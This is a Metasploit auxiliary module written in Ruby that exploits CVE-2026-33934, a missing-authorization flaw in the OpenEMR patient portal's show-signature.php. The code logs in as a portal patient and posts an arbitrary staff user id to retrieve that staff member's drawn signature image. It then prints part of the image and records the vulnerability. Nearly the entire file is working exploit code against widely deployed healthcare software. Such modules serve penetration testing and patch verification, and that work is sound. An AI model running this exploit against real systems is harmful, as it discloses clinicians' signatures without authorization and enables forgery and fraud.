##
# This module requires Metasploit: https://metasploit.com/download
# Current source: https://github.com/rapid7/metasploit-framework
##

class MetasploitModule < Msf::Auxiliary
  include Msf::Exploit::Remote::HttpClient
  include Msf::Auxiliary::Report

  def initialize(info = {})
    super(
      update_info(
        info,
        'Name' => 'OpenEMR prior to 8.0.0.3 Portal show-signature.php Missing Authorization (Staff Signature Disclosure)',
        'Description' => %q{
          Missing authorization (CWE-862) in portal/sign/lib/show-signature.php in OpenEMR prior to
          8.0.0.3. In the patient-portal path the endpoint trusts the POST body `user` value with no
          check (the non-portal path verifies user == authUserID; the companion save-signature.php
          was hardened but this read endpoint was not). Any authenticated portal patient can
          retrieve the drawn signature image of any staff member by POSTing type=admin-signature and
          an arbitrary user id. This module logs in as a portal patient and reads a target staff
          user's admin-signature, confirming the sig_image is disclosed. Read-only.
        },
        'Author' => ['AMENDER', 'Rezwanul Haque'],
        'License' => MSF_LICENSE,
        'References' => [['CVE', '2026-33934']],
        'DisclosureDate' => '2026-03-25',
        'Notes' => {
          'Stability' => [CRASH_SAFE],
          'Reliability' => [REPEATABLE_SESSION],
          'SideEffects' => [IOC_IN_LOGS]
        }
      )
    )

    register_options(
      [
        OptString.new('TARGETURI', [true, 'The base path to OpenEMR', '/']),
        OptString.new('SITE', [true, 'OpenEMR site ID', 'default']),
        OptString.new('USERNAME', [true, 'Portal login username (the attacker patient)', '']),
        OptString.new('PASSWORD', [true, 'Portal password', '']),
        OptString.new('EMAIL', [true, 'Portal patient email (sign-in email, if enforced)', '']),
        OptInt.new('TARGETUSER', [true, 'Staff user id whose admin-signature to steal', 1]),
        OptString.new('MARKER', [false, 'Optional expected sig_image marker to assert disclosure', ''])
      ]
    )
  end

  def merge_cookies(jar, res)
    res.get_cookies.to_s.split(';').each do |kv|
      k, v = kv.strip.split('=', 2)
      jar[k] = v if k && !k.empty? && !v.nil?
    end
    jar
  end

  def jar_str(jar)
    jar.map { |k, v| "#{k}=#{v}" }.join('; ')
  end

  def portal_login
    jar = {}
    res = send_request_cgi('method' => 'GET',
                           'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'index.php'),
                           'vars_get' => { 'site' => datastore['SITE'] })
    return nil unless res

    merge_cookies(jar, res)
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'get_patient_info.php'),
      'cookie' => jar_str(jar),
      'vars_post' => { 'uname' => datastore['USERNAME'], 'pass' => datastore['PASSWORD'],
                       'passaddon' => datastore['EMAIL'], 'languageChoice' => '1' }
    )
    return nil unless res

    if res.headers['Location'].to_s.include?('&w')
      print_error("Portal login failed (#{res.headers['Location'].to_s.split('index.php').last})")
      return nil
    end
    merge_cookies(jar, res)
    print_good('Portal login successful')
    jar_str(jar)
  end

  def run
    cookie = portal_login
    return if cookie.nil?

    body_json = JSON.generate({ 'pid' => 0, 'user' => datastore['TARGETUSER'],
                                'type' => 'admin-signature', 'is_portal' => true })
    res = send_request_cgi(
      'method' => 'POST',
      'uri' => normalize_uri(datastore['TARGETURI'], 'portal', 'sign', 'lib', 'show-signature.php'),
      'cookie' => cookie,
      'ctype' => 'application/json',
      'data' => body_json
    )
    unless res
      print_error('No response from show-signature.php')
      return
    end

    body = res.body.to_s
    err = body.include?('error') && !body.include?('sig')
    waiting = body.include?('waiting')
    marker_ok = datastore['MARKER'].to_s.empty? ? nil : body.include?(datastore['MARKER'])
    # a disclosed signature is a non-empty, non-error payload (data URL / base64 / marker)
    got_sig = !err && !waiting && body.length > 4

    print_status("POST show-signature.php user=#{datastore['TARGETUSER']} type=admin-signature as portal '#{datastore['USERNAME']}' -> HTTP #{res.code}, len=#{body.length}")
    print_status("error=#{err}, waiting=#{waiting}, signature returned=#{got_sig}" + (marker_ok.nil? ? '' : ", marker present=#{marker_ok}"))

    confirmed = marker_ok.nil? ? got_sig : marker_ok
    if confirmed
      print_good('CVE-2026-33934 confirmed - portal patient retrieved a staff member\'s ' \
                 'admin-signature by supplying an arbitrary user id (no authorization). CWE-862.')
      print_line(body[0, 120])
      report_vuln(host: rhost, port: rport, name: name, refs: references,
                  info: 'portal show-signature.php staff signature disclosure')
    else
      print_error('Not confirmed (error/waiting - seed a filed admin-signature for TARGETUSER)')
    end
  end
end
